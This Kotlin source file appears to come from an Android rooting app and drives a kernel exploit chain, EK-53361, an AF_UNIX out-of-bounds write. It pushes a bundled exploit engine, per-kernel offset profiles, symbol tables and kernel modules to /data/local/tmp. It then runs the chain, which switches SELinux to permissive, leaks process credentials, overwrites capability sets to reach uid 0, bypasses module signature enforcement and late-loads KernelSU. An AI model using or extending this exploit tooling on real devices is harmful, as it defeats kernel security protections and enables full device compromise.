package com.extractkit.app

import android.content.Context
import android.os.Build
import java.util.concurrent.LinkedBlockingQueue
import java.util.concurrent.TimeUnit
import kotlinx.coroutines.CancellationException
import kotlinx.coroutines.currentCoroutineContext
import kotlinx.coroutines.ensureActive

/**
 * 9.458: EK-53361（AF_UNIX GC OOB，`__skb_unlink` 满宽 64 位写）可行性链。
 *
 * 与 99491 完全无关：不抢槽、不读 freed slot 残留、不写 securebits，
 * 只做四件事 —— safegate 开 permissive、credleak 泄子进程 cred、
 * 用一次配对写把 CAP_SETUID/CAP_SYS_MODULE 落到 cap_permitted/cap_bset、
 * 再由 credchild 自己 setuid(0) 并把 `/proc/self/status` 打出来。
 * 9.459 (m11014)：拿到 uid0 + caps 之后，credchild 的 execprobe 会以 envp=0 执行
 * 我们下发的 post.sh（53361 主引擎从 env EK53361_POST 读路径再经 argv 传递；链脚本 ek53361_chain.sh:89 已导出），
 * 那段脚本以 root 身份把管理器自家的 ksud(.so) 落盘、late-load 装 kernelsu 模块，
 * 顺序与 9.453 验证过的 ksu_boot.c 一致（late-load -> /data/adb/ksud -> install -> /proc/modules）。
 */
internal object Ek53361 {

    const val DIR = "/data/local/tmp/ek53361"
    private const val ENGINE_ASSET = "payload/ek53361/EK-53361"
    /** 9.509：签名硬拦时的原语引擎（LingRoot 2.4.0 的 exp53361，只做 --target sig_enforce）。 */
    private const val SIG_ASSET = "payload/ek53361/EK-53361-SIG"
    private const val SCRIPT_ASSET = "payload/ek53361/ek53361_chain.sh"
    private const val POST_ASSET = "payload/ek53361/ek53361_post.sh"

    /** 9.481: ko 的未定义符号 -> 本 boot 绝对地址，需要 per-release 的 kallsyms 精简表。
     *  精简表是 53361 专用的一份 curation（post.sh 靠 `ek*.ksyms` 前缀合并，与全量表撞名会覆盖），
     *  所以留在链目录；全量表是通用资产，见 SYMLIB_KALLSYMS。 */
    private const val KSYMS_ASSET_DIR = "payload/ek53361/ksyms"

    /** 公共符号库：按内核 token 命名的全量 kallsyms（`NAME 0xADDR`，gzip）。任何链都可以直接引用。 */
    private const val SYMLIB_KALLSYMS = "symlib/kallsyms"
    private const val KSYMS_DIR = "$DIR/ksyms"
    // 9.471 (m12211): 用户定案「只走管理器线路，删掉所有其他路线」——53361 不再随包带任何 .ko，
    // 装载完全交给管理器自家 ksud 的 late-load（capsule：在内存里打 kernel_init/load_module
    // 补丁后 ksu_ext_load_module，不走 finit_module）。9.469 的 bundled 6.6 ko 与 9.470 的
    // lkm/<KMI>.ko、extractko 三条路线全部删除。9.511 又把 9.501 恢复的 per-KMI 随包 ko 也删了：
    // KMI 只看主.次（6.6.118 与 6.6.127 同属 6.6），GKI 同 KMI 内 ABI 稳定，直接用管理器 so 里那颗。
    private const val SCRIPT = "$DIR/ek53361_chain.sh"
    private const val ENGINE = "$DIR/EK-53361"
    private const val PROFILE = "$DIR/EK-53361.profile"
    private const val POST = "$DIR/post.sh"
    // 9.676（用户 m07797）：ko 一律用随包自打的那六颗（assets/payload/ek53361/lkm/），
    //   管理器 .so 里的 extractko 只在「随包没有本机 KMI」时作回落，见 post.sh 的 EK53361_KO_FALLBACK。
    private const val LKM_ASSET_DIR = "payload/ek53361/lkm"
    private const val KO = "$DIR/kernelsu.ko"

    /** 三段加起来最长约 8×200 + 3×300 次尝试，留足 30 分钟。 */
    private const val DEADLINE_SEC = 1800L

    private fun asset(ctx: Context, name: String): ByteArray? =
        runCatching { ctx.assets.open(name).use { it.readBytes() } }.getOrNull()

    suspend fun run(
        ctx: Context,
        managerPkg: String,
        kernel: String,
        log: (String) -> Unit,
        onStage: (String) -> Unit,
        /** ① 推送文件 / ② 执行提权 两段由调用方上屏。 */
        onPhase: ((RunPhase) -> Unit)? = null,
    ): Outcome {
        val engine = asset(ctx, ENGINE_ASSET)
            ?: return Outcome(false, "EK53361_NO_ENGINE", "apk 里缺少 $ENGINE_ASSET")
        // 9.503: 表内内核用随包 profile；表外的只要本机标定过，就按本机符号表现场生成
        val hit = Ek53361Table.forKernel(kernel)
        val kmi0 = Ek53361Table.kmiOf(kernel)
        val localKs = runCatching { EkSymsStore.textFor(ctx, kernel) }.getOrNull()
        val generated: String? = if (hit == null) {
            if (localKs == null) {
                return Outcome(
                    false,
                    "EK53361_NO_KERNEL",
                    "53361 内置表里有 ${Ek53361Table.ENTRIES.size} 条 per-build profile，这台（$kernel）不在表内；" +
                        "先在「标定」里导入本机 boot.img，标定成功后会按本机符号表现场生成 profile",
                )
            }
            Ek53361Gen.build(ctx, kernel, kmi0, localKs) ?: return Outcome(
                false,
                "EK53361_NO_KERNEL",
                "本机已标定，但 $kmi0 的 53361 模板生成失败：需要 worker / selinux / prepare_creds / skb / core_pattern 五个锚点，且随包模板必须可读",
            )
        } else null
        val prof: ByteArray
        if (generated != null) {
            prof = generated.toByteArray(Charsets.UTF_8)
        } else {
            val profilePath = Ek53361Table.assetPath(hit!!)
            prof = asset(ctx, profilePath)
                ?: return Outcome(false, "EK53361_NO_PROFILE", "apk 里缺少 $profilePath")
        }
        val tok = hit?.token ?: "local"
        val scriptTpl = asset(ctx, SCRIPT_ASSET)
            ?: return Outcome(false, "EK53361_NO_SCRIPT", "apk 里缺少 $SCRIPT_ASSET")
        val postTpl = asset(ctx, POST_ASSET)
            ?: return Outcome(false, "EK53361_NO_POST", "apk 里缺少 $POST_ASSET")
        // 9.7xx（审查 G1-02 / G2-01）：$DIR 必须是 0777（uid0 子进程没有 CAP_DAC_OVERRIDE），
        // 于是「App 写进去」到「引擎 exec 它」之间有一个同域应用可插手的窗口。修法不是收权限位，
        // 而是把本轮下发字节的 sha256 作为字面量渲染进两个脚本，uid0/shell 侧 exec 前逐个比对：
        // 攻击者能改 0777 里的文件，改不了已经在我们手里的脚本字面量，一改就对不上。
        val engineSha = sha256Hex(engine)
        if (managerPkg.isBlank()) {
            return Outcome(false, "EK53361_NO_MANAGER", "没有根管理器包名，装不了 ksud")
        }
        // 9.461 (m11250): 先在 shell（uid 2000）里把管理器包内最大的 lib/arm64/*.so 解析出来，
        // 绝对路径写进 post.sh —— uid0 + 私有 mount ns 里再跑 pm path 不可靠。
        val ksuSo = resolveManagerSo(managerPkg)
        log("· ek53361: 打分选中的管理器 ksud = " + (ksuSo ?: "(未解析到，post.sh 自己打分)"))
        // 模板占位符按 post.sh 里的使用位置做单引号安全转义/白名单净化，不裸拼 shell。
        val sigBytes = if (String(prof, Charsets.UTF_8).contains("sig_enforce_link=")) asset(ctx, SIG_ASSET) else null
        val sigSha = sigBytes?.let { sha256Hex(it) }.orEmpty()
        // 预拷的 $D/ksud 也会被 post.sh exec，同样钉字节（读的是管理器自家 lib/arm64 下的原始 .so）。
        val ksudSha = ksuSo?.let { sha256OfFile(it) }.orEmpty()
        // 9.676（用户 m07797）：ko 用随包自打的那颗，字节钉一起渲染进 post.sh。
        val koAsset = lkmAssetFor(kernel, Build.VERSION.SDK_INT)
        val ko = koAsset?.let { asset(ctx, it) }
        val koSha = ko?.let { sha256Hex(it) }.orEmpty()
        val koKmi = koAsset?.let { lkmKmiOf(it) }.orEmpty()
        val post = renderPost(
            String(postTpl, Charsets.UTF_8), managerPkg, ksuSo.orEmpty(), kernel, engineSha, sigSha, ksudSha,
            koSha, koKmi,
        )
            .toByteArray(Charsets.UTF_8)
        val script = renderChain(String(scriptTpl, Charsets.UTF_8), sha256Hex(post), sha256Hex(prof), engineSha)
            .toByteArray(Charsets.UTF_8)

        log(
            if (hit != null) {
                "· ek53361: 内核 $kernel → ${hit.token}（${Ek53361Table.pretty(hit)}）" +
                    " · " + Ek53361Table.statusLabel(hit)
            } else {
                "· ek53361: 内核 $kernel 不在内置表 · 生成【${Ek53361Table.CANDIDATE_STATUS}】profile" +
                    "（KMI $kmi0，同 KMI 模板 ${Ek53361Gen.templateKey(kmi0) ?: "none"}；" +
                    "结构偏移继承模板，不计为已支持）"
            },
        )
        log(
            "· ek53361: 引擎 ${engine.size} B / profile ${prof.size} B / 脚本 ${script.size} B" +
                " / post ${post.size} B (mgr=$managerPkg)",
        )
        // 9.676（用户 m07797）：ko 来源明确写在 ① 段，别让人再猜「装的是谁的模块」。
        log(
            if (ko != null) {
                "· ek53361: 自打 ko " + koKmi + " " + ko.size + " B → " + KO + "（sha256 " + koSha.take(12) + "…）"
            } else {
                "! ek53361: 随包只有 5.15 / 6.1 / 6.6 / 6.12 / 6.18 五组 ko，本机 KMI（" +
                    Ek53361Table.kmiOf(kernel) + "）没有对应，只能回落到管理器 .so 里抽"
            },
        )
        // 9.478: 先诊断再落盘 —— 上一版 push 在设备侧 stat 到 0 B 却没有任何异常，
        // 所以把身份 / 目录属主 / 剩余空间 / 残留一起打进日志，清干净再推。
        onPhase?.invoke(RunPhase.PREPARE)
        val (mk, mkOut) = Shell.exec(
            "echo id-probe; id; rm -rf $DIR 2>/dev/null; mkdir -p $DIR && chmod 777 $DIR; " +
                "ls -ldn $DIR 2>&1; df -h /data 2>/dev/null | tail -n 1",
        )
        log("· ek53361: 预检 " + mkOut.trim().replace("\n", " | "))
        if (mk != 0) return Outcome(false, "EK53361_NO_DIR", "mkdir $DIR failed: $mkOut")

        val pushes = mutableListOf(
            Triple(ENGINE, engine, true),
            Triple(PROFILE, prof, false),
            Triple(SCRIPT, script, true),
            Triple(POST, post, true),
        )
        if (ko != null) pushes.add(Triple(KO, ko, false))
        // 9.509: 只有 profile 带 sig_enforce_link 才带签名原语引擎（省 621 KB，也避免没锚点还去试）。
        if (String(prof, Charsets.UTF_8).contains("sig_enforce_link=")) {
            val sig = sigBytes
            if (sig != null) {
                pushes.add(Triple("$DIR/EK-53361-SIG", sig, true))
                log("· ek53361: 签名原语引擎 " + sig.size + " B -> $DIR/EK-53361-SIG（force 时先清 sig_enforce 再装）")
            } else {
                log("! ek53361: apk 里缺 $SIG_ASSET，签名为 force 的机器只能停在 uid0")
            }
        }
        val ksFile = "ek53361-" + tok + ".ksyms"
        // 9.486: 本机标定过就优先用本机那张全表（bindko 只取它缺的符号），
        // 否则回落到 apk 内置的 per-build 表。
        val ksyms = localKs ?: asset(ctx, "$KSYMS_ASSET_DIR/$ksFile")
        val ksSrc = if (localKs != null) "本机标定" else "apk 内置"
        if (ksyms != null) {
            Shell.exec("mkdir -p $KSYMS_DIR")
            pushes.add(Triple("$KSYMS_DIR/$ksFile", ksyms, false))
            log("· ek53361: ksyms " + ksyms.size + " B（" + ksSrc + "）-> $KSYMS_DIR/$ksFile（bindko 绑未定义符号）")
        } else {
            log("! ek53361: 没有可用符号表（本机未标定，apk 也没有 $KSYMS_ASSET_DIR/$ksFile）。先在「标定」里导入本机 boot.img 生成符号表，否则 bindko 跳过、模块符号多半 ENOENT")
        }
        // 9.494: 全量 kallsyms（整份符号表，压 gz 随包带）。精简表 271 个名字覆盖不到管理器
        // ko 的全部未定义符号（如 kmalloc_large），漏掉的会被 bindko 留成 UND → loadko ENOENT。
        // post.sh 会 gzip -dc 解压，并把 `ek*.ksyms`（精简、先到先得）与 `full*.ksyms` 合并。
        run {
            val gzName = "ek53361-full-" + tok + ".ksg"
            val gz = if (hit == null) null else asset(ctx, "$SYMLIB_KALLSYMS/" + tok + ".ksg")
            if (gz != null) {
                pushes.add(Triple("$KSYMS_DIR/full-" + tok + ".ksg", gz, false))
                log("· ek53361: 全量 kallsyms " + gz.size + " B（gz）-> $KSYMS_DIR/full-" + tok + ".ksg（post.sh 解压并改名为 .ksyms）")
            } else if (localKs != null) {
                // 9.520: 本机标定已经产出了这颗内核的全量表（通常 3~4 MB，比随包 gz 更全且同 build），
                // 这时缺的只是 apk 内的副本，不该再提示用户去标定。
                log("· ek53361: 全量符号表用本机标定那份（" + localKs.size + " B），apk 未随包该 build 的副本")
            } else {
                log("! ek53361: symlib 里没有这颗 build 的全量 kallsyms（symlib/kallsyms/" + tok + ".ksg）。请在「标定」里导入本机 boot.img，标定成功后会自动生成本机符号表并优先使用")
            }
        }
        // 9.673（用户第 2 条）：不再回读 sha256 复核 —— pushFile 已按服务端长度核过一遍并修执行位，
        // 推完立刻跑链；失败时把 rc 与输出原样交回失败口径。
        for ((path, bytes, exec) in pushes) {
            val (rc, out) = Shell.pushFile(path, bytes, exec)
            if (rc != 0) return Outcome(false, "EK53361_PUSH_FAILED", "push $path failed: $out")
        }
        // 9.464: 管理器 ksud 先由 uid 2000 拷到 $DIR/libksud.so；exec_probe（那时仍持有
        // CAP_SETFCAP）会在 exec sh 之前给这份副本打 security.capability，ksud 再 exec
        // 时才不会掉 CAP_SYS_MODULE —— 否则它自己那条 capsule 装载路径也起不来。
        if (ksuSo != null) {
            val q = shSingleQuote(ksuSo)
            val (cp, cpOut) = Shell.exec("rm -f $DIR/ksud $DIR/libksud.so; cp -f $q $DIR/ksud && chmod 0755 $DIR/ksud && test -x $DIR/ksud && wc -c < $DIR/ksud")
            if (cp != 0) log("! ek53361: 预拷 ksud 失败（post.sh 会按同门槛重新自选）：$cpOut")
            else log("· ek53361: 预拷 ksud → $DIR/ksud（${cpOut.trim()} B，真名 ksud）")
        }
        // 9.674（m07384 第 2 条）：同 Ek99235，① 段给一行可见结果（ksuSo 另算 1 个）。
        log("✓ 推送完毕：" + (pushes.size + if (ksuSo != null) 1 else 0) + " 个文件（" + DIR + "）")

        // POSIX 前缀赋值：脚本与它 fork 的引擎都能读到 EK53361_MGR
        onPhase?.invoke(RunPhase.EXEC)
        val session = Shell.stream("EK53361_MGR=" + shellWord(managerPkg) + " sh $SCRIPT", tracked = true)
            ?: return Outcome(false, "EK53361_NO_SHELL", Shell.error() ?: "UserService 未连接")

        val queue = LinkedBlockingQueue<String>()
        val readError = java.util.concurrent.atomic.AtomicReference<String?>(null)
        val reader = Thread {
            try {
                val br = java.io.BufferedReader(
                    java.io.InputStreamReader(session.input, Charsets.UTF_8),
                )
                while (true) {
                    val line = br.readLine() ?: break
                    queue.put(line)
                }
            } catch (t: Throwable) {
                // 服务/流异常结束不是正常 EOF：记录后由主循环判失败。
                readError.set(t.toString())
            } finally {
                runCatching { queue.put(EOF) }
            }
        }.apply {
            isDaemon = true
            name = "ek53361-reader"
            start()
        }

        var result = ""
        val notes = StringBuilder()
        val deadline = System.currentTimeMillis() + DEADLINE_SEC * 1000L
        var timedOut = false
        var eof = false
        try {
            while (true) {
                // 协作取消：每轮 poll 前检查，取消异常一路外抛，不被 finally 吞掉。
                currentCoroutineContext().ensureActive()
                val line = queue.poll(150, TimeUnit.MILLISECONDS)
                if (line == null) {
                    if (System.currentTimeMillis() > deadline) {
                        timedOut = true
                        break
                    }
                    continue
                }
                if (line == EOF) {
                    eof = true
                    if (readError.get() != null) log("! ek53361: log reader failed: " + readError.get())
                    break
                }
                log(line)
                when {
                    line.contains("EK53361_STAGE=") -> onStage(
                        when {
                            line.contains("safegate") -> "53361 safegate（selinux）"
                            line.contains("credleak") -> "53361 泄 cred"
                            line.contains("capwrite") -> "53361 写 cap（配对）"
                            line.contains("proof") -> "53361 自证 uid0"
                            line.contains("ksud") -> "53361 装 ksud"
                            else -> "53361 运行中"
                        },
                    )
                    line.startsWith("EK53361_RESULT=") -> result = line.removePrefix("EK53361_RESULT=")
                    line.startsWith("EK53361_") -> notes.appendLine(line)
                }
            }
        } finally {
            // 正常 EOF -> close()；超时 / 取消 / 异常 -> terminate() 结束远端 shell。
            // 读线程出错时 finally 也会补一个 EOF 哨兵，那不是干净退出：必须 terminate()，
            // 否则 close() 只关本地流，远端 tracked 链脚本/引擎会成孤儿继续跑。
            // 清理只吞普通异常，CancellationException 原样重抛。
            cleanupQuietly { reader.interrupt() }
            val cleanEof = eof && readError.get() == null
            if (cleanEof) cleanupQuietly { session.close() } else cleanupQuietly { session.terminate() }
        }

        readError.get()?.let {
            return Outcome(false, "EK53361_READ_ERROR", "log reader failed before clean EOF: $it\n" + LogFmt.tailLines(notes.toString()))
        }
        if (result.isEmpty()) {
            val why = if (timedOut) "timeout after $DEADLINE_SEC s" else "no EK53361_RESULT line"
            return Outcome(
                false,
                "EK53361_NO_VERDICT",
                why + "\n" + LogFmt.tailLines(notes.toString()),
            )
        }
        val layers = ChainVerdict.parse(result)
        // 9.588: 成功与否只看 EK53361_RESULT 行首 OK（module_live 成功行 root=0，root 已不是成功条件），与 Ek99235 一致。
        val ok = layers.ok
        // 9.588: 管理器是否就绪统一由 RunModel 按 /proc/modules 判，这里不再自报注册态
        val detail = buildString {
            appendLine("ek53361 verdict: $result")
            append(LogFmt.tailLines(notes.toString()))
        }.trim()
        if (!ok) log("! ek53361: $result")
        // m01283③：失败码就是结果行首 token（R0…R13），界面据此显示具体原因，不再统一成一句话。
        val failCode = result.trim().substringBefore(' ')
        val stage = if (ok) {
            "EK53361_OK"
        } else if (failCode.matches(Regex("R[0-9]+"))) {
            "EK53361_" + failCode
        } else {
            "EK53361_FAILED"
        }
        return Outcome(
            ok,
            stage,
            detail,
            verify = (listOf("EK53361_MGR=" + layers.mgrState) + notes.toString().lines().filter { it.startsWith("EK53361_") }).takeLast(12),
        )
    }

        /**
     * 9.466（m11675「不要固定死 libksud.so 这个名字，打分选取 so」）：
     * 管理器会把自家的 ksud 改名成任意 lib*.so（SukiSU Nova 就是 libwlpnzczzls.so），
     * 所以不能按文件名找、也不能只认体积；这里照 99491 的 ksu_stage.sh 那套**打分**：
     *   含 "kernelsu.ko" +6 / 含 "late-load" +5 / 含 "/data/adb/ksud" +2 /
     *   文件名含 ksud +4、kernelsu +3、ksu +1 / 体积 > 500 KB +1；同分取体积大的。
     * 打分在 shell 里一次采集证据（ELF 魔数 + 三条 strings 命中 + 体积），Kotlin 用纯函数评分/选择。
     * 入选门槛：ELF 魔数必须正确、路径必须是 lib/arm64 下的 .so、分数 >= MIN_MANAGER_SO_SCORE。
     * 纯文件名 + 体积最多只有 5 分，所以不到 8 分的文件必然没有真实 KSU 内容证据，绝不让
     * 「恰好大于 500 KB 的无关 .so」入选。post.sh 里有同一门槛的独立实现，不依赖这里的结果。
     */
    private fun resolveManagerSo(managerPkg: String): String? {
        val pkg = shellWord(managerPkg)
        val (r1, apkOut) = Shell.exec("pm path $pkg")
        if (r1 != 0) return null
        val apk = apkOut.lineSequence()
            .firstOrNull { it.startsWith("package:") }
            ?.removePrefix("package:")?.trim()?.takeIf { it.isNotEmpty() }
            ?: return null
        val libd = apk.substringBeforeLast('/') + "/lib/arm64"
        val q = shSingleQuote(libd)
        // 每行输出 `elf ko late adb size path`；只扫 lib/arm64/*.so（glob 不递归，不碰其它 ABI 目录）。
        val cmd = "for f in $q/*.so; do [ -f \"\$f\" ] || continue; " +
            "sz=\$(wc -c < \"\$f\" 2>/dev/null); [ -n \"\$sz\" ] || continue; " +
            "magic=\$(head -c 4 \"\$f\" 2>/dev/null | od -An -tx1 2>/dev/null | tr -d ' \\n'); " +
            "e=0; [ \"\$magic\" = \"7f454c46\" ] && e=1; " +
            "ko=0; grep -qa 'kernelsu\\.ko' \"\$f\" 2>/dev/null && ko=1; " +
            "ll=0; grep -qa 'late-load' \"\$f\" 2>/dev/null && ll=1; " +
            "ad=0; grep -qa '/data/adb/ksud' \"\$f\" 2>/dev/null && ad=1; " +
            "echo \"\$e \$ko \$ll \$ad \$sz \$f\"; done"
        val (r2, out) = Shell.exec(cmd)
        if (r2 != 0) return null
        return selectManagerSo(parseManagerSoScan(out))?.path
    }

    // ------------------------------------------------------------ 管理器 so 纯函数评分/选择

    /** 最低有效分：名字 + 体积最多 5 分（ksud +4、>500KB +1），8 分必然要求真实的 KSU 内容证据。 */
    internal const val MIN_MANAGER_SO_SCORE = 8

    internal data class ManagerSoCandidate(
        val path: String,
        val size: Long,
        val elf: Boolean,
        val hasKernelsuKo: Boolean,
        val hasLateLoad: Boolean,
        val hasAdbKsud: Boolean,
    )

    internal fun managerSoNameScore(name: String): Int = when {
        name.contains("ksud") -> 4
        name.contains("kernelsu") -> 3
        name.contains("ksu") -> 1
        else -> 0
    }

    /** +6 kernelsu.ko / +5 late-load / +2 /data/adb/ksud / 名字 ksud +4、kernelsu +3、ksu +1 / >500KB +1。 */
    internal fun managerSoScore(c: ManagerSoCandidate): Int {
        var s = 0
        if (c.hasKernelsuKo) s += 6
        if (c.hasLateLoad) s += 5
        if (c.hasAdbKsud) s += 2
        s += managerSoNameScore(c.path.substringAfterLast('/'))
        if (c.size > 500_000L) s += 1
        return s
    }

    /** 只接受 `<...>/lib/arm64/<name>.so` 的单层文件名，拒绝路径穿越和其它 ABI 目录。 */
    internal fun isArm64SoPath(path: String): Boolean {
        if (!path.endsWith(".so")) return false
        val slash = path.lastIndexOf('/')
        if (slash <= 0) return false
        val name = path.substring(slash + 1)
        if (name.isEmpty() || name == "." || name == ".." || name.contains('\\')) return false
        return path.substring(0, slash).endsWith("/lib/arm64")
    }

    /** 过滤非 ELF、非 lib/arm64、分数不够的候选；先按分数降序，同分取体积大的。 */
    internal fun selectManagerSo(candidates: List<ManagerSoCandidate>): ManagerSoCandidate? =
        candidates.asSequence()
            .filter { it.elf && isArm64SoPath(it.path) }
            .map { it to managerSoScore(it) }
            .filter { it.second >= MIN_MANAGER_SO_SCORE }
            .sortedWith(compareByDescending<Pair<ManagerSoCandidate, Int>> { it.second }.thenByDescending { it.first.size })
            .firstOrNull()?.first

    /** 解析 shell 采集行 `elf ko late adb size path`（path 为最后一个字段，可含空格）。 */
    internal fun parseManagerSoScan(out: String): List<ManagerSoCandidate> {
        val list = ArrayList<ManagerSoCandidate>()
        for (ln in out.lineSequence()) {
            val t = ln.trim().split(' ', limit = 6)
            if (t.size < 6) continue
            val elf = t[0].toIntOrNull() ?: continue
            val ko = t[1].toIntOrNull() ?: continue
            val ll = t[2].toIntOrNull() ?: continue
            val ad = t[3].toIntOrNull() ?: continue
            val sz = t[4].toLongOrNull() ?: continue
            val path = t[5].trim()
            if (path.isEmpty()) continue
            list.add(ManagerSoCandidate(path, sz, elf == 1, ko == 1, ll == 1, ad == 1))
        }
        return list
    }

    // ------------------------------------------------------------ post.sh 模板安全渲染

    /** POSIX 单引号转义：任何内容都变成一个安全 shell word（换行/引号都只是字面量）。 */
    internal fun shSingleQuote(v: String): String = "'" + v.replace("'", "'\\''") + "'"

    /** 包名白名单 [A-Za-z0-9._-]，换行/引号/空白/元字符一律剔除。 */
    internal fun safePkgName(v: String): String =
        v.filter { (it in 'a'..'z') || (it in 'A'..'Z') || (it in '0'..'9') || it == '.' || it == '_' || it == '-' }

    /** 内核 release 白名单 [A-Za-z0-9._+-]，去掉换行/引号/空白/元字符。 */
    internal fun safeKernelRelease(v: String): String =
        v.filter { (it in 'a'..'z') || (it in 'A'..'Z') || (it in '0'..'9') || it in "._-+" }

    /** 路径净化：剔除控制字符（换行、制表、DEL），单引号交给 shSingleQuote 转义。 */
    internal fun safePath(v: String): String = v.filter { it.code >= 0x20 && it.code != 0x7f }

    /**
     * 9.676（用户 m07797）：随包六颗 lkm 的索引（androidN, 主.次, 文件名）。
     * 5.15 有两颗（android13 / android14），所以只按主.次 选不出来，必须 androidN 一起看。
     */
    private val LKM_TABLE: List<Triple<Int, String, String>> = listOf(
        Triple(13, "5.15", "kernelsu-android13-5.15.ko"),
        Triple(14, "5.15", "kernelsu-android14-5.15.ko"),
        Triple(14, "6.1", "kernelsu-android14-6.1.ko"),
        Triple(15, "6.6", "kernelsu-android15-6.6.ko"),
        Triple(16, "6.12", "kernelsu-android16-6.12.ko"),
        Triple(17, "6.18", "kernelsu-android17-6.18.ko"),
    )

    /**
     * 按本机 KMI 选随包 ko，返回 asset 相对路径；选不到返回 null（交给 post.sh 回落管理器 so）。
     *
     * 判据就是 GKI 的两条既有约定：主.次 是 ABI 边界；同一 5.15 下再按 androidN 分 android13 / android14。
     * androidN 优先从 `uname -r` 的 `androidNN` 段取，取不到才用 SDK_INT 推（34→14 / 35→15 / 36→16）。
     * 主.次 只对应一颗时（6.1 / 6.6 / 6.12 / 6.18）不知道 androidN 也能命中；5.15 不行，宁可不选。
     */
    internal fun lkmAssetFor(kernel: String, sdk: Int): String? {
        val rel = safeKernelRelease(kernel)
        val mm = Regex("[0-9]+\\.[0-9]+").find(rel)?.value ?: return null
        val android = Regex("android([0-9]+)").find(rel)?.groupValues?.get(1)?.toIntOrNull()
            ?: sdkToAndroid(sdk)
        val same = LKM_TABLE.filter { it.second == mm }
        if (android != null) same.firstOrNull { it.first == android }?.let { return LKM_ASSET_DIR + "/" + it.third }
        return same.singleOrNull()?.let { LKM_ASSET_DIR + "/" + it.third }
    }

    /** KMI 标签，例如 `android14-6.1`；只用于日志与 post.sh 的 KO_WANT。 */
    internal fun lkmKmiOf(assetPath: String): String =
        assetPath.substringAfterLast('/').removePrefix("kernelsu-").removeSuffix(".ko")

    private fun sdkToAndroid(sdk: Int): Int? = when (sdk) {
        in 31..32 -> 12
        33 -> 13
        34 -> 14
        35 -> 15
        36 -> 16
        else -> null
    }

    /**
     * 按 ek53361_post.sh 里的使用位置填占位符：
     *  - `MGR=__MGR__` / `KSO=__KSU_SO__` 是模板里仅有的两个取值占位符（裸赋值位，模板里不带引号），
     *    填入的是「净化 + 单引号包起来」的完整 shell word，换行/引号/分号/$ 都不会变成语法；
     *  - `KON=__KON__` 留空：post.sh 自己从 profile 的 ksu_module_name 回落 kernelsu。
     *  - `__KERNEL__` 当前模板已不使用（post.sh 自己 `uname -r` 取 REL），这里保留替换只是兼容旧模板，属无害空转。
     */
    internal fun renderPost(
        template: String,
        managerPkg: String,
        ksuSo: String,
        kernel: String,
        engineSha: String = "",
        sigSha: String = "",
        ksudSha: String = "",
        koSha: String = "",
        koKmi: String = "",
    ): String =
        template
            .replace("__MGR__", shSingleQuote(safePkgName(managerPkg)))
            .replace("__KSU_SO__", shSingleQuote(safePath(ksuSo)))
            .replace("__KERNEL__", shSingleQuote(safeKernelRelease(kernel)))
            .replace("__KON__", "")
            // 9.7xx（G1-02/G2-01）：只允许 [0-9a-f]{64} 或以空串占位（没下发 SIG 时整段跳过校验）。
            .replace("__ENGINE_SHA__", hashWord(engineSha))
            .replace("__SIG_SHA__", hashWord(sigSha))
            .replace("__KSUD_SHA__", hashWord(ksudSha))
            // 9.676（m07797）：自打 ko 的字节钉与 KMI 标签，同样只放白名单字符，注入不进来。
            .replace("__KO_SHA__", hashWord(koSha))
            .replace("__KO_KMI__", kmiWord(koKmi))

    /**
     * 链脚本同样带三个字节钉：post.sh / profile / 引擎。chain.sh 以 uid 2000 跑，
     * 在 export EK53361_POST 与引擎 exec 之前比对，不符直接 R13 退出（fail-closed）。
     */
    internal fun renderChain(template: String, postSha: String, profileSha: String, engineSha: String): String =
        template
            .replace("__POST_SHA__", hashWord(postSha))
            .replace("__PROFILE_SHA__", hashWord(profileSha))
            .replace("__ENGINE_SHA__", hashWord(engineSha))

    /** 只接受 64 位小写 hex，其它一律当「无期望值」处理，避免把注入串送进脚本。 */
    private fun hashWord(v: String): String =
        if (v.length == 64 && v.all { (it in '0'..'9') || (it in 'a'..'f') }) v else ""

    /** KMI 标签白名单 [a-z0-9.-]，最长 24；其它字符（换行、引号、分号）一律剔除。 */
    private fun kmiWord(v: String): String =
        v.filter { (it in 'a'..'z') || (it in '0'..'9') || it == '.' || it == '-' }.take(24)

    /**
     * 目标是一个 shell 读得到的路径（管理器 lib/arm64 下的 .so）：让 shell 算一次摘要，
     * 拿到的值作为期望写进 post.sh，用来在 exec 之前确认 $D/ksud 没被换过。
     * 拿不到就返回空串 —— 校验自动降级为「不校验」，不因为环境缺工具把链打断。
     */
    private suspend fun sha256OfFile(path: String): String {
        val q = shSingleQuote(path)
        val (rc, out) = Shell.exec("sha256sum $q 2>/dev/null || toybox sha256sum $q 2>/dev/null")
        if (rc == 255) return ""
        return Regex("[0-9a-f]{64}").find(out)?.value.orEmpty()
    }

    private fun sha256Hex(bytes: ByteArray): String {
        val md = java.security.MessageDigest.getInstance("SHA-256")
        return md.digest(bytes).joinToString("") { b -> "%02x".format(b.toInt() and 0xff) }
    }

    /** finally 清理：只吞普通异常，CancellationException 原样重抛。 */
    private inline fun cleanupQuietly(block: () -> Unit) {
        try {
            block()
        } catch (ce: CancellationException) {
            throw ce
        } catch (_: Throwable) {
        }
    }

    /** 包名只含 [A-Za-z0-9._]，但仍做一次白名单，避免拼进 shell 时被注入。 */
    private fun shellWord(v: String): String =
        if (v.all { it.isLetterOrDigit() || it == '.' || it == '_' || it == '-' }) v
        else shSingleQuote(v)

    private const val EOF = "<<ek53361-eof>>"
}
